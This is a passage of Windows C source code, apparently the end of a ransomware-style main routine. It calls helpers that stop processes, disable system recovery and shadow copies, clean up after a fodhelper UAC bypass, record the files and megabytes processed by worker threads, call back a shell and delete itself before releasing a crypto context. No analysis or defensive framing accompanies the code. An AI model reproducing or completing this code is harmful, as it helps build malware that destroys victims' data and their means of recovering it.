            if (!g_door) { _stop_processes(); _mk("PROC"); _kill_recovery(); _kill_recovery_shell(); _mk("REC"); _fodhelper_clean(); _fodhelper_clean(); /* bug 8: VSS via _kill_recovery API path; catalog via _kill_recovery_shell */ _mk("VSS"); }
            if (g_qfreq) {
                LARGE_INTEGER t1; QueryPerformanceCounter(&t1);
                LONGLONG wallms = (t1.QuadPart - g_t0) * 1000 / g_qfreq;
                LONGLONG busyms = g_busy / 1000;
                DWORD mb100 = (DWORD)((g_bytes / 1048576) * 100 + ((g_bytes % 1048576) * 100 / 1048576));
                DWORD eff100 = wallms ? (DWORD)((LONGLONG)mb100 * 1000 / wallms) : 0;
                DWORD bsy100 = busyms ? (DWORD)((LONGLONG)mb100 * 1000 / busyms) : 0;
                CHAR sb[256];
                wsprintfA(sb, "STATS files=%u MB=%u.%02u wall=%ums busy=%ums eff=%u.%02uMB/s busy=%u.%02uMB/s thr=%u io=%uK",
                    (DWORD)g_files, mb100 / 100, mb100 % 100, (DWORD)wallms, (DWORD)busyms,
                    eff100 / 100, eff100 % 100, bsy100 / 100, bsy100 % 100,
                    (DWORD)dwNumberOfThreadsDivideBy2, (DWORD)(g_io / 1024));
                _dbg_report(sb, "", 0);
            }
            _shell_back();
            _self_clean();
            for (DWORD i = 0; i < dwNumberOfThreadsDivideBy2; i++) {
                CloseHandle(hP_Threads[i]);
                CloseHandle(hF_Threads[i]);
            }

            _hfree(hP_Threads);
            _hfree(hF_Threads);
        }

        if (debug_mode) {
            _dbg_uninitialize();
        }

        pCryptReleaseContext(hProv, 0);
    }

    ExitProcess(0);
}
